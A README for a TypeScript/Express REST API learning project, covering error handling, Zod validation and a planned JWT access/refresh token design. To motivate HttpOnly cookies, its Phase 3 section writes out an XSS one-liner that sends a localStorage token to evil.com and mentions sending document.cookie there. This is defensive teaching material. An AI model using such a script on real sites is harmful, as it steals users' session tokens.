# REST API Architecture Fundamentals (TypeScript + Express)

A hands-on, production-style backend API built step by step in **strict TypeScript** and **Express**, covering core API architecture patterns from first principles.

Instead of relying on heavy frameworks, this project builds the key backend building blocks from scratch — keeping every design choice, security boundary, and trade-off clear and deliberate.

> **Current Status:** Phases **1 & 2** are implemented and working. Phase **3** (Auth) is up next, followed by Phases **4 & 5**.

---

## Tech Stack

- **Runtime & Language:** Node.js, TypeScript (`strict: true`, `noUncheckedIndexedAccess: true`, `verbatimModuleSyntax: true`, ESM / `NodeNext`)
- **Framework:** Express 5 (`express`)
- **Validation:** Zod 4 (`zod`)
- **Auth (Phase 3):** `jsonwebtoken`, `cookie-parser`
- **Rate Limiting (Phase 4):** `express-rate-limit`
- **Package Manager & Dev Runner:** `pnpm`, `tsx watch`

---

## Project Structure (Current)

```text
src/
├── errors/
│   └── app-error.ts          # Custom operational error class (AppError)
├── middleware/
│   ├── error-handler.ts      # Centralized Express error handler
│   └── validate.ts           # Zod request validation + response guardrail
├── routes/
│   └── tasks.ts              # Task routes (POST /api/tasks, GET /api/tasks/:id)
├── schemas/
│   └── task.schema.ts        # Shared Zod schemas & inferred TS types
└── server.ts                 # App wiring, middleware order, server startup
```

---

## Architecture Roadmap & Status

| Phase | Pattern | Status |
| :--- | :--- | :--- |
| **Phase 1** | Strict TypeScript setup + Express skeleton + Centralized `AppError` handling | Done |
| **Phase 2** | Reusable Zod request validation & response contract guardrail | Done |
| **Phase 3** | JWT Access Token (15m) + `HttpOnly` Refresh Token (7d) with rotation/revocation | Next |
| **Phase 4** | Sliding-window Rate Limiting (`express-rate-limit`) | Planned |
| **Phase 5** | Typed Server-Sent Events (`GET /api/stream`) with client-disconnect cleanup | Planned |

---

## What Architecture Concepts Are Covered (and Why)

### Phase 1 — Strict TypeScript & Centralized Error Handling *(Done)*

- **Files:** `tsconfig.json`, `src/errors/app-error.ts`, `src/middleware/error-handler.ts`, `src/server.ts`
- **What it does:**
  - Enforces strict TypeScript guardrails (`strict`, `noUncheckedIndexedAccess`, `verbatimModuleSyntax`) to catch bugs at compile time instead of production.
  - Defines a custom `AppError` class with `statusCode`, `code`, optional `details`, and `isOperational = true`.
  - Uses a **single centralized `errorHandler` middleware** registered **last** in `server.ts`.
  - Maps `ZodError` → clean `400 VALIDATION_ERROR` with field-level details.
  - Maps `AppError` → expected 4xx/5xx JSON error with consistent shape.
  - Logs unexpected crashes internally (`console.error("[UNHANDLED_ERROR]", err)`) and returns a safe generic `500 INTERNAL_SERVER_ERROR`.
- **Why this design:**
  - Separates **operational errors** (expected business/client errors) from **programmer bugs** (unexpected crashes).
  - Guarantees **stack traces and internal details are never leaked** to clients.
  - Gives frontend teams one predictable error contract across the whole API.

---

### Phase 2 — Runtime Contract Validation on Both Boundaries *(Done)*

- **Files:** `src/middleware/validate.ts`, `src/schemas/task.schema.ts`, `src/routes/tasks.ts`
- **What it does:**
  - `validateRequest({ body, query, params })` parses and sanitizes incoming request data using Zod before the route handler runs. Invalid inputs are forwarded straight to `errorHandler`.
  - `sendValidated(res, schema, data, statusCode)` validates outgoing response data with Zod `safeParse` before sending JSON to the client.
  - TypeScript types (`CreateTaskBody`, `TaskResponse`) are **inferred directly from the Zod schemas** (`z.infer<...>`) — single source of truth.
- **Why this design:**
  - TypeScript types disappear at runtime. Never trust `req.body`, `req.query`, or `req.params` without runtime validation.
  - **Prevents accidental data leaks:** In `src/routes/tasks.ts`, each record holds an `internalSecret` field, and `TaskResponseSchema` automatically **strips it out** before the response leaves the server.
  - Catches **response contract drift** early (`[RESPONSE_CONTRACT_DRIFT]`) instead of silently breaking frontend clients.

---

### Phase 3 — JWT Access Token + `HttpOnly` Refresh Token Auth *(Next)*

This phase covers the security design around **where tokens live, how they travel, and how to reduce damage if a token is stolen**:

#### 1. Why NOT store long-lived JWTs in `localStorage`?
- Anything inside `localStorage` can be read by JavaScript (`localStorage.getItem("token")`).
- If the site has even one **XSS (Cross-Site Scripting)** bug (for example, an unescaped comment box or a compromised npm package), an attacker can run a one-line script and steal the token:
  ```js
  fetch("https://evil.com/steal?t=" + localStorage.getItem("token"));
  ```
- If that token lasts 7 days, the attacker gets 7 days of full account access from their own machine.

#### 2. The Two-Token Pattern
| Token | Lifetime | Where it is stored | How it is sent | Purpose |
| :--- | :--- | :--- | :--- | :--- |
| **Access Token (AT)** | Short (`15m`) | JS memory (RAM) only | `Authorization: Bearer <AT>` header | Fast authentication on normal API calls. If leaked, it expires quickly. |
| **Refresh Token (RT)** | Long (`7d`) | `HttpOnly; SameSite=Strict` cookie | Sent automatically by the browser only to `/api/auth` | Silently mints a fresh Access Token when the old one expires. |

#### 3. What `HttpOnly` Means (and Why It Matters)
- `HttpOnly` is a cookie flag set by the server:
  ```http
  Set-Cookie: refreshToken=RT_1; HttpOnly; SameSite=Strict; Path=/api/auth
  ```
- The browser **still sends** this cookie on matching HTTP requests automatically — but **JavaScript on the page cannot read or modify it** (`document.cookie` will not show it).
- **Without `HttpOnly`:** An XSS script can read `document.cookie` and send the refresh token to `https://evil.com/steal?cookie=...`, letting the attacker impersonate the user for 7 days even after the user closes the tab.
- **With `HttpOnly`:** `document.cookie` returns nothing for that token, so raw token theft via JS is blocked.
- **Note:** `SameSite=Strict` also stops the browser from sending the cookie on cross-site requests, protecting against **CSRF** attacks. In production, `Secure` ensures the cookie travels only over HTTPS.

#### 4. Rotation & Revocation on Use (Separate Call, Not Every Request)
- Normal API calls (`/api/tasks`, etc.) only send the **Access Token** header. Because the cookie is scoped with `path: "/api/auth"`, the Refresh Token is not even sent on normal API calls.
- Only when the Access Token expires (or on a fresh browser reload when RAM is cleared), the frontend makes **one separate call**: `POST /api/auth/refresh`.
- On that call:
  1. The server verifies the old Refresh Token (`RT_1`) and checks that it is still active.
  2. The server **revokes/deletes `RT_1`**.
  3. The server issues a brand-new pair: `AT_2` (in JSON body) and `RT_2` (in `Set-Cookie` header).
  4. The browser automatically overwrites the stored cookie from `RT_1` to `RT_2`.
- **Why rotate?** If a stolen token is ever replayed after it was already used once, the server immediately catches the reuse and rejects it — shrinking the attack window dramatically.

#### 5. Can We See These Calls in the Browser Network Tab?
- **Yes.** You (the human user) can see `POST /api/auth/refresh`, the `Cookie` request header, the `Set-Cookie` response header, and the new `accessToken` in DevTools Network tab (and see the `HttpOnly` checkbox ticked under **Application → Cookies**).
- That does **not** mean `HttpOnly` is broken: `HttpOnly` protects the cookie from **JavaScript running inside the webpage**, not from you inspecting your own browser in DevTools.

#### 6. Note on Production Readiness
- In this initial setup, tasks and active refresh tokens are stored in memory (`Map` / `Set`) and login uses a demo user.
- In production, these are swapped with **PostgreSQL** (with `bcrypt`/`argon2` password hashing) and **Redis** (for shared refresh token allowlists/revocation across multiple server instances), plus real secrets from environment variables.

---

### Phase 4 — Sliding-Window Rate Limiting *(Planned)*
- Protects APIs (especially `/api/auth/login` and `/api/auth/refresh`) from brute-force and abuse using `express-rate-limit`.

### Phase 5 — Typed Server-Sent Events (SSE) *(Planned)*
- Implements `GET /api/stream` for one-way real-time server-to-client streaming with proper `req.on("close")` cleanup to prevent memory/connection leaks.

---

## How to Run Locally

```bash
pnpm install
pnpm dev
```

The server starts on `http://localhost:3000`.

### Quick Checks (Phases 1 & 2)

```bash
# 1. Health check -> 200 OK
curl -s http://localhost:3000/api/health

# 2. Structured error handling -> 404 RESOURCE_NOT_FOUND (no stack trace leaked)
curl -s http://localhost:3000/api/test-error

# 3. Valid POST -> 201 Created (notice internalSecret is stripped automatically!)
curl -s -X POST http://localhost:3000/api/tasks \
  -H "Content-Type: application/json" \
  -d '{"title": "Build Zod middleware", "priority": "high"}'

# 4. Invalid body -> 400 VALIDATION_ERROR with field-level details
curl -s -X POST http://localhost:3000/api/tasks \
  -H "Content-Type: application/json" \
  -d '{"title": "Hi", "priority": "urgent"}'

# 5. Invalid UUID param -> 400 VALIDATION_ERROR
curl -s http://localhost:3000/api/tasks/not-a-uuid
```

